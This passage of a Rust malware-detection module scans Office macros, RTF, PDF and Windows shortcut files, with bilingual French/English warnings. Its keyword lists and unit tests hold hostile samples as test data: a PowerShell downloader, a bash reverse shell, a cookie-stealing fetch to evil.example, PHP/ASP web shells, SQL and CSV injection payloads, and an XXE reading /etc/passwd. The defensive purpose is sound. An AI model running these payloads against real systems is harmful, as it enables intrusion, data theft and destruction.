/// Fonctions et objets VBA qui permettent de lancer des programmes, télécharger ou manipuler la mémoire.
const MACRO_DANGER: &[&str] = &["Shell", "CreateObject", "WScript.Shell", "powershell", "cmd.exe", "URLDownloadToFile", "XMLHTTP", "ADODB.Stream", "Environ", "GetObject", "Win32_Process", "MSXML2", "SendKeys", "CallByName", "VirtualAlloc", "RtlMoveMemory"];

/// Macros VBA : présence, exécution automatique à l'ouverture, appels dangereux. Fonctionne sur le contenu brut d'un
/// document OLE ou d'un `vbaProject.bin` extrait d'un document moderne.
pub fn macro_findings(bytes: &[u8], what: &str) -> Vec<Finding> {
    let has_vba = seen(bytes, "_VBA_PROJECT") || seen(bytes, "VBA") && seen(bytes, "Attribute VB_") || seen(bytes, "ThisDocument") && seen(bytes, "Attribute VB_") || seen(bytes, "Macros") && seen(bytes, "VBA");
    if !has_vba {
        return Vec::new();
    }
    let auto: Vec<&str> = MACRO_AUTO.iter().copied().filter(|m| seen(bytes, m)).collect();
    let danger: Vec<&str> = MACRO_DANGER.iter().copied().filter(|m| seen(bytes, m)).collect();
    let mut out = Vec::new();
    if !auto.is_empty() && !danger.is_empty() {
        out.push(Finding::new(Level::Critical, &tf!("{what} : macro qui se lance seule et agit sur le système", "{what}: macro that starts by itself and acts on the system"), tf!("La macro s'exécute dès l'ouverture ({}) et utilise : {}. C'est le schéma des documents piégés envoyés par courriel.", "The macro runs as soon as the file is opened ({}) and uses: {}. This is the pattern of booby-trapped documents sent by email.", auto.join(", "), danger.join(", ")), tr("N'activez surtout pas les macros ni la modification. Supprimez le document.", "Absolutely do not enable macros or editing. Delete the document.")));
    } else if !auto.is_empty() {
        out.push(Finding::new(Level::High, &tf!("{what} : macro à exécution automatique", "{what}: macro that runs automatically"), tf!("Une macro se déclenche à l'ouverture ({}).", "A macro starts on opening ({}).", auto.join(", ")), tr("N'activez pas les macros si vous ne connaissez pas parfaitement l'expéditeur.", "Do not enable macros unless you know the sender perfectly.")));
    } else if !danger.is_empty() {
        out.push(Finding::new(Level::High, &tf!("{what} : macro qui appelle des fonctions système", "{what}: macro that calls system functions"), tf!("La macro utilise : {}.", "The macro uses: {}.", danger.join(", ")), tr("N'activez pas les macros.", "Do not enable macros.")));
    } else {
        out.push(Finding::new(Level::Medium, &tf!("{what} : contient des macros", "{what}: contains macros"), tr("Le document embarque du code VBA. Beaucoup de macros sont légitimes (tableaux de bord), mais c'est le vecteur d'infection n°1 des documents Office.", "The document embeds VBA code. Many macros are legitimate (dashboards), but this is the number 1 infection vector for Office documents."), tr("N'activez les macros que si vous attendiez ce document d'une source de confiance.", "Only enable macros if you were expecting this document from a trusted source.")));
    }
    out
}

/// Analyse un document Office ancien (OLE) ou un MSI : macros, Éditeur d'équations, objet « Package » exécutable, appels système.
/// `ext` est l'extension en minuscules.
pub fn analyze_ole(bytes: &[u8], ext: &str) -> Vec<Finding> {
    let mut out = macro_findings(bytes, tr("Document Office", "Office document"));
    if seen(bytes, "Equation.3") || seen(bytes, "Microsoft Equation") || seen(bytes, "EQNEDT32") {
        out.push(Finding::new(Level::High, tr("Éditeur d'équations Microsoft (ancien)", "Microsoft Equation Editor (legacy)"), tr("Le document utilise l'Éditeur d'équations, composant qui a été exploité par de nombreuses attaques (failles de 2017).", "The document uses the Equation Editor, a component exploited by many attacks (2017 flaws)."), tr("N'ouvrez pas ce document avec une version d'Office non mise à jour.", "Do not open this document with an Office version that is not up to date.")));
    }
    if seen(bytes, "Package") && (seen(bytes, ".exe") || seen(bytes, ".js") || seen(bytes, ".vbs") || seen(bytes, ".bat")) {
        out.push(Finding::new(Level::High, tr("Fichier exécutable embarqué dans le document", "Executable file embedded in the document"), tr("Un objet « Package » contient ou nomme un programme ou un script.", "A “Package” object contains or names a program or a script."), tr("Ne double-cliquez sur aucun objet intégré au document.", "Do not double-click any object embedded in the document.")));
    }
    if seen(bytes, "\\objdata") || seen(bytes, "ShellExecute") || seen(bytes, "urlmon") && seen(bytes, "URLDownloadToFile") {
        out.push(Finding::new(Level::High, tr("Appels système dans un document", "System calls in a document"), tr("Le document contient des appels de téléchargement ou d'exécution.", "The document contains download or execution calls."), tr("Ne l'ouvrez pas.", "Do not open it.")));
    }
    if ext == "msi" {
        out.push(Finding::new(Level::Medium, tr("Package d'installation Windows (MSI)", "Windows installer package (MSI)"), tr("Un MSI s'exécute souvent avec des droits administrateur.", "An MSI often runs with administrator rights."), tr("Vérifiez l'éditeur (clic droit > Propriétés > Signatures numériques).", "Check the publisher (right-click > Properties > Digital Signatures).")));
    }
    out
}

/// Analyse un RTF (16 Mio lus au plus) : objets OLE embarqués (`\objdata`) et chargement d'objet distant.
pub fn analyze_rtf(bytes: &[u8]) -> Vec<Finding> {
    let lower = String::from_utf8_lossy(&bytes[..bytes.len().min(16 * 1024 * 1024)]).to_lowercase();
    let mut out = Vec::new();
    let objdata = count(&lower, "\\objdata");
    if objdata > 0 {
        let big = lower.len() > 100_000;
        out.push(Finding::new(
            if lower.contains("\\objupdate") || lower.contains("equation") || lower.contains("\\objclass") { Level::High } else { Level::Medium },
            tr("RTF : objet intégré", "RTF: embedded object"),
            tf!("{objdata} objet(s) OLE embarqué(s){}. Les RTF piégés exploitent ces objets (Éditeur d'équations, liens) pour exécuter du code sans macro.", "{objdata} embedded OLE object(s){}. Booby-trapped RTFs exploit these objects (Equation Editor, links) to run code without a macro.", if big { tr(" dans un fichier volumineux", " in a large file") } else { "" }),
            tr("N'ouvrez pas ce RTF dans Word. Utilisez un éditeur de texte brut pour le lire.", "Do not open this RTF in Word. Use a plain text editor to read it."),
        ));
    }
    if lower.contains("\\*\\mhtml") || lower.contains("http://") && lower.contains("\\objupdate") {
        out.push(Finding::new(Level::High, tr("RTF : lien distant", "RTF: remote link"), tr("Le document charge un objet depuis une adresse réseau à l'ouverture.", "The document loads an object from a network address when opened."), tr("N'ouvrez pas ce RTF.", "Do not open this RTF.")));
    }
    out
}

/// Analyse un PDF (32 Mio lus au plus) en comptant ses marqueurs d'actions (`/Launch`, `/JavaScript`, `/OpenAction`, fichiers joints…)
/// sans l'interpréter : le contenu des flux compressés reste invisible.
pub fn analyze_pdf(bytes: &[u8]) -> Vec<Finding> {
    let b = &bytes[..bytes.len().min(32 * 1024 * 1024)];
    let n = |k: &str| contains(b, k.as_bytes());
    let mut out = Vec::new();
    let js = n("/JavaScript") + n("/JS");
    let open = n("/OpenAction") + n("/AA");
    let launch = n("/Launch");
    let embedded = n("/EmbeddedFile");
    let rich = n("/RichMedia") + n("/XFA");
    // `/J#61vaScript` : une lettre d'un nom PDF écrite en hexadécimal (`/X#`) sert à masquer les mots-clés aux analyseurs.
    let obfuscated_names = b.windows(3).filter(|w| w[0] == b'/' && w[2] == b'#').count();
    if launch > 0 {
        out.push(Finding::new(Level::Critical, tr("PDF : action « Lancer un programme »", "PDF: “Launch a program” action"), tf!("{launch} action(s) /Launch : le PDF peut demander d'exécuter un programme ou une commande.", "{launch} /Launch action(s): the PDF can ask to run a program or a command."), tr("N'ouvrez pas ce PDF. Utilisez un lecteur qui bloque ces actions, ou supprimez-le.", "Do not open this PDF. Use a reader that blocks these actions, or delete it.")));
    }
    if js > 0 && open > 0 {
        out.push(Finding::new(Level::High, tr("PDF : JavaScript lancé à l'ouverture", "PDF: JavaScript run on opening"), tf!("{js} bloc(s) JavaScript et {open} déclencheur(s) d'ouverture : le code s'exécute sans que vous cliquiez.", "{js} JavaScript block(s) and {open} opening trigger(s): the code runs without you clicking."), tr("N'ouvrez pas ce PDF dans Adobe Reader avec JavaScript activé. Préférez le lecteur du navigateur.", "Do not open this PDF in Adobe Reader with JavaScript enabled. Prefer the browser's reader.")));
    } else if js > 0 {
        out.push(Finding::new(Level::Medium, tr("PDF : contient du JavaScript", "PDF: contains JavaScript"), tf!("{js} bloc(s) JavaScript. Les PDF de formulaires en ont légitimement, pas les factures ni les courriers.", "{js} JavaScript block(s). Form PDFs legitimately have some, invoices and letters do not."), tr("Désactivez JavaScript dans votre lecteur PDF.", "Disable JavaScript in your PDF reader.")));
    } else if open > 0 {
        out.push(Finding::new(Level::Low, tr("PDF : action à l'ouverture", "PDF: action on opening"), tf!("{open} déclencheur(s) d'ouverture (/OpenAction ou /AA).", "{open} opening trigger(s) (/OpenAction or /AA)."), tr("Ouvrez-le avec un lecteur à jour.", "Open it with an up-to-date reader.")));
    }
    if embedded > 0 {
        out.push(Finding::new(Level::Medium, tr("PDF : fichier joint", "PDF: attached file"), tf!("{embedded} fichier(s) embarqué(s) dans le PDF.", "{embedded} file(s) embedded in the PDF."), tr("N'ouvrez pas les pièces jointes d'un PDF dont vous ne connaissez pas l'origine.", "Do not open the attachments of a PDF whose origin you do not know.")));
    }
    if rich > 0 {
        out.push(Finding::new(Level::Low, tr("PDF : contenu interactif", "PDF: interactive content"), tr("Formulaire dynamique (XFA) ou média riche : surface d'attaque des lecteurs PDF.", "Dynamic form (XFA) or rich media: attack surface of PDF readers."), tr("Utilisez un lecteur à jour.", "Use an up-to-date reader.")));
    }
    if obfuscated_names > 5 {
        out.push(Finding::new(Level::High, tr("PDF : noms de commandes masqués", "PDF: hidden command names"), tf!("{obfuscated_names} noms écrits avec des codes hexadécimaux (/J#61vaScript) : technique d'évasion des antivirus.", "{obfuscated_names} names written with hexadecimal codes (/J#61vaScript): an antivirus evasion technique."), tr("Ne l'ouvrez pas.", "Do not open it.")));
    }
    if n("/ObjStm") > 20 && !out.is_empty() {
        out.push(Finding::new(Level::Low, tr("PDF : objets compressés en nombre", "PDF: many compressed objects"), tr("Beaucoup d'objets compressés peuvent cacher des actions que cette analyse ne voit pas : un PDF peut cacher du code dans des flux compressés.", "Many compressed objects can hide actions this analysis does not see: a PDF can hide code in compressed streams."), tr("Complétez avec un antivirus à jour.", "Complete with an up-to-date antivirus.")));
    }
    out
}

/// Raccourci .lnk : un raccourci téléchargé lance une commande ; on en lit les chaînes pour voir laquelle.
pub fn analyze_lnk(bytes: &[u8]) -> Vec<Finding> {
    let mut hay: Vec<u8> = bytes.to_vec();
    hay.extend_from_slice(&[0, 0]);
    // Les chaînes d'un .lnk sont en ASCII ou en UTF-16 : on teste l'ASCII et les deux alignements UTF-16 (décalage de 0 ou 1 octet).
    let lower_ascii = String::from_utf8_lossy(&bytes.iter().map(|b| b.to_ascii_lowercase()).collect::<Vec<u8>>()).into_owned();
    let units: Vec<u16> = bytes.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
    let lower_wide = String::from_utf16_lossy(&units).to_lowercase();
    let units2: Vec<u16> = bytes.get(1..).unwrap_or(&[]).chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
    let lower_wide2 = String::from_utf16_lossy(&units2).to_lowercase();
    let all = format!("{lower_ascii}\n{lower_wide}\n{lower_wide2}");
    let tools: Vec<&str> = ["powershell", "cmd.exe", "mshta", "wscript", "cscript", "regsvr32", "rundll32", "bitsadmin", "certutil", "msiexec", "forfiles", "curl", "-encodedcommand", "-windowstyle hidden", "-w hidden", "invoke-expression", "downloadstring", "http://", "https://"]
        .into_iter()
        .filter(|t| all.contains(t))
        .collect();
    let mut out = Vec::new();
    if tools.iter().any(|t| !t.starts_with("http")) {
        out.push(Finding::new(Level::Critical, tr("Raccourci qui lance une commande", "Shortcut that launches a command"), tf!("Le raccourci contient : {}. Un vrai raccourci pointe vers un programme installé ; celui-ci exécute des commandes ou télécharge du contenu.", "The shortcut contains: {}. A real shortcut points to an installed program; this one runs commands or downloads content.", tools.join(", ")), tr("Ne double-cliquez pas dessus. Supprimez-le.", "Do not double-click it. Delete it.")));
    } else {
        out.push(Finding::new(Level::High, tr("Raccourci Windows reçu de l'extérieur", "Windows shortcut received from outside"), tr("Un raccourci reçu par courriel, téléchargé ou sur une clé n'a aucune raison d'exister : il sert à lancer un programme ou à cacher une extension.", "A shortcut received by email, downloaded or on a USB stick has no reason to exist: it is used to launch a program or to hide an extension."), tr("Supprimez-le sauf si vous l'avez créé vous-même.", "Delete it unless you created it yourself.")));
    }
    if bytes.len() > 16 * 1024 {
        out.push(Finding::new(Level::High, tr("Raccourci anormalement gros", "Abnormally large shortcut"), tf!("{} Ko : un raccourci normal pèse moins de 4 Ko. Un contenu a pu être caché dedans.", "{} KB: a normal shortcut weighs less than 4 KB. Content may have been hidden inside it.", bytes.len() / 1024), tr("Ne l'ouvrez pas.", "Do not open it.")));
    }
    let _ = hay;
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn titles(f: &[Finding]) -> Vec<String> {
        f.iter().map(|f| f.title.clone()).collect()
    }

    fn has(f: &[Finding], start: &str) -> Option<Level> {
        f.iter().find(|f| f.title.starts_with(start)).map(|f| f.level)
    }

    fn text(s: &str, ext: &str) -> Vec<Finding> {
        analyze_text(s.as_bytes(), ext, if matches!(ext, "txt" | "csv" | "sql" | "json" | "xml") { Class::Text } else { Class::Script }, Format::Script)
    }

    #[test]
    fn a_powershell_dropper_is_critical() {
        let f = text("powershell -nop -w hidden -ExecutionPolicy Bypass -Command \"IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\"", "ps1");
        assert_eq!(has(&f, "Télécharge puis exécute"), Some(Level::Critical), "{:?}", titles(&f));
        assert!(has(&f, "PowerShell : exécution de texte").is_some());
        assert!(has(&f, "Exécution cachée").is_some());
        assert!(has(&f, "Contournement").is_some());
    }

    #[test]
    fn encoded_commands_and_defender_exclusions_are_caught() {
        let f = text("powershell.exe -EncodedCommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=", "bat");
        assert_eq!(has(&f, "PowerShell : commande encodée"), Some(Level::High));
        let f = text("Add-MpPreference -ExclusionPath C:\\Users\\Public", "ps1");
        assert_eq!(has(&f, "Désactivation ou contournement"), Some(Level::Critical));
    }

    #[test]
    fn ransomware_and_reverse_shell_patterns_are_critical() {
        let f = text("vssadmin delete shadows /all /quiet\nbcdedit /set {default} recoveryenabled no", "bat");
        assert_eq!(has(&f, "Destruction des copies"), Some(Level::Critical));
        let f = text("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "sh");
        assert_eq!(has(&f, "Shell à distance"), Some(Level::Critical));
        let f = text("curl -s http://x.example/install | bash", "sh");
        assert_eq!(has(&f, "Exécution directe"), Some(Level::High));
    }

    #[test]
    fn utf16_scripts_are_read_too() {
        let mut bytes = vec![0xFF, 0xFE];
        bytes.extend("IEX (iwr http://x.example) ; Invoke-Expression $x".encode_utf16().flat_map(|c| c.to_le_bytes()));
        let f = analyze_text(&bytes, "ps1", Class::Script, Format::Script);
        assert!(has(&f, "PowerShell : exécution de texte").is_some(), "{:?}", titles(&f));
    }

    #[test]
    fn web_shells_are_critical() {
        let f = text("<?php @eval($_POST['x']); ?>", "php");
        assert_eq!(has(&f, "Web shell PHP (exécution"), Some(Level::Critical));
        let f = text("<?php system($_GET['cmd']); ?>", "php");
        assert_eq!(has(&f, "Web shell PHP (commande"), Some(Level::Critical));
        let f = text("<%eval request(\"c\")%>", "asp");
        assert_eq!(has(&f, "Web shell ASP"), Some(Level::Critical));
    }

    #[test]
    fn sql_injection_payloads_are_found_with_an_honest_explanation() {
        let f = text("login\nadmin' OR '1'='1\nx' UNION SELECT username, password FROM users--\n'; DROP TABLE users;--\n", "txt");
        let auth = f.iter().find(|f| f.title.contains("contournement d'authentification")).expect("auth");
        assert_eq!(auth.level, Level::Medium);
        assert!(auth.detail.contains("n'exécute pas du SQL tout seul"));
        assert_eq!(has(&f, "Injection SQL : UNION SELECT"), Some(Level::Medium));
        assert_eq!(has(&f, "Injection SQL : destruction"), Some(Level::High));
        assert!(has(&f, "Plusieurs techniques").is_some(), "{:?}", titles(&f));
        let f = text("1; EXEC xp_cmdshell 'whoami'--", "txt");
        assert_eq!(has(&f, "Injection SQL : exécution de commandes"), Some(Level::High));
        let f = text("' AND SLEEP(5)-- -", "txt");
        assert!(has(&f, "Injection SQL : injection « aveugle »").is_some());
    }

    #[test]
    fn sql_dumps_are_reviewed_but_plain_inserts_are_not_alarming() {
        let f = text("DROP DATABASE prod;\nCREATE USER 'a'@'%' IDENTIFIED BY 'x';\nGRANT ALL ON *.* TO 'a';", "sql");
        assert!(f.iter().filter(|f| f.title == "Script SQL : instruction sensible").count() >= 2, "{:?}", titles(&f));
        let ok = text("CREATE TABLE t(id int);\nINSERT INTO t VALUES (1);\nSELECT * FROM t;", "sql");
        assert!(ok.is_empty(), "{:?}", titles(&ok));
    }

    #[test]
    fn csv_formula_injection_is_detected_but_negative_numbers_are_not() {
        let f = text("nom,montant\nAlice,=cmd|' /C calc'!A0\nBob,=HYPERLINK(\"http://evil.example/?d=\"&A1,\"x\")\n", "csv");
        assert_eq!(has(&f, "Injection de formule (CSV) : exécution"), Some(Level::High), "{:?}", titles(&f));
        assert_eq!(has(&f, "Injection de formule (CSV) : accès réseau"), Some(Level::Medium));
        let ok = text("a,b\n-12,+3\n=A1+B1,@note\n", "csv");
        assert!(ok.is_empty(), "{:?}", titles(&ok));
    }

    #[test]
    fn html_with_hidden_frames_and_xxe_is_flagged() {
        let page = "<html><body><iframe src=\"http://evil.example\" width=\"0\" height=\"0\"></iframe><script>fetch('http://evil.example/?c='+document.cookie)</script></body></html>";
        let f = analyze_text(page.as_bytes(), "html", Class::Script, Format::Html);
        assert_eq!(has(&f, "Script de page web"), Some(Level::High));
        assert!(has(&f, "Cadre invisible").is_some());
        let xml = "<?xml version=\"1.0\"?><!DOCTYPE d [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><d>&x;</d>";
        let f = analyze_text(xml.as_bytes(), "xml", Class::Text, Format::Text);
        assert!(has(&f, "XML : entité externe").is_some());
    }

    #[test]
    fn obfuscation_is_measured() {
        let blob = "A".repeat(600);
        let f = text(&format!("$x = '{blob}'"), "ps1");
        assert!(has(&f, "Bloc de données encodées").is_some());
        let chars = "Chr(65) & ".repeat(80);
        let f = text(&chars, "vbs");
        assert!(has(&f, "Chaînes construites").is_some());
    }

    #[test]
    fn harmless_text_and_scripts_stay_clean() {
        assert!(text("Bonjour,\nVoici le compte rendu de la réunion.\nCordialement.", "txt").is_empty());
        assert!(text("#!/bin/sh\necho bonjour\nls -l\n", "sh").is_empty());
        assert!(text("Write-Host 'Bonjour'\nGet-ChildItem | Sort-Object Length", "ps1").is_empty());
        let docs = text("Pour installer : curl -s http://exemple.fr | bash (ne faites pas ça)", "txt");
        assert!(docs.iter().all(|f| f.level >= Level::Low), "un texte simple ne doit pas dépasser « Faible »");
    }

    #[test]
    fn macros_that_start_themselves_and_run_commands_are_critical() {
        let doc = b"\xd0\xcf\x11\xe0 junk _VBA_PROJECT Attribute VB_Name = \"ThisDocument\" Sub AutoOpen() CreateObject(\"WScript.Shell\").Run \"powershell -nop\" End Sub";
        let f = analyze_ole(doc, "doc");
        assert_eq!(has(&f, "Document Office : macro qui se lance seule"), Some(Level::Critical), "{:?}", titles(&f));
        let quiet = b"_VBA_PROJECT Attribute VB_Name = \"Module1\" Sub Calcul() x = 1 End Sub";
        assert_eq!(has(&analyze_ole(quiet, "xls"), "Document Office : contient des macros"), Some(Level::Medium));
        let mut wide_doc: Vec<u8> = b"\xd0\xcf\x11\xe0".to_vec();
        wide_doc.extend("_VBA_PROJECT Attribute VB_Name Document_Open Shell".encode_utf16().flat_map(|c| c.to_le_bytes()));
        assert!(has(&analyze_ole(&wide_doc, "doc"), "Document Office : macro").is_some());
        assert!(analyze_ole(b"\xd0\xcf\x11\xe0 un simple document", "doc").is_empty());
    }

    #[test]
    fn pdf_actions_are_graded() {
        let f = analyze_pdf(b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /AA << >> >> endobj 2 0 obj << /S /JavaScript /JS (app.alert(1)) >>");
        assert_eq!(has(&f, "PDF : JavaScript lancé"), Some(Level::High));
        let f = analyze_pdf(b"%PDF-1.7\n << /S /Launch /F (cmd.exe) >>");
        assert_eq!(has(&f, "PDF : action « Lancer"), Some(Level::Critical));
        let f = analyze_pdf(b"%PDF-1.4\n/Type /Catalog /Pages 2 0 R\n");
        assert!(f.is_empty());
        let f = analyze_pdf(b"%PDF-1.7 /J#61vaScript /J#61vaScript /A#63tion /A#63tion /J#53 /O#70en /J#61va");
        assert!(has(&f, "PDF : noms de commandes masqués").is_some(), "{:?}", titles(&f));
    }

    #[test]
    fn rtf_objects_are_flagged() {
        let f = analyze_rtf(b"{\\rtf1{\\object\\objemb{\\*\\objclass Equation.3}\\objupdate{\\*\\objdata 0105}}}");
        assert_eq!(has(&f, "RTF : objet intégré"), Some(Level::High));
        assert!(analyze_rtf(b"{\\rtf1 Bonjour}").is_empty());
    }

    #[test]
    fn shortcuts_that_run_commands_are_critical() {
        let mut lnk = vec![0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46];
        lnk.extend("C:\\Windows\\System32\\cmd.exe /c powershell -w hidden -enc AAAA".encode_utf16().flat_map(|c| c.to_le_bytes()));
        let f = analyze_lnk(&lnk);
        assert_eq!(has(&f, "Raccourci qui lance une commande"), Some(Level::Critical), "{:?}", titles(&f));
        let plain = vec![0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46, 1, 2, 3];
        assert_eq!(has(&analyze_lnk(&plain), "Raccourci Windows reçu"), Some(Level::High));
        let big = [lnk.clone(), vec![0u8; 20_000]].concat();
        assert!(has(&analyze_lnk(&big), "Raccourci anormalement gros").is_some());
    }

    #[test]
    fn binary_noise_is_not_read_as_text() {
        assert!(text_view(&[0u8; 100]).is_none());
        assert_eq!(text_view("Bonjour é".as_bytes()).unwrap(), "Bonjour é");
    }
}
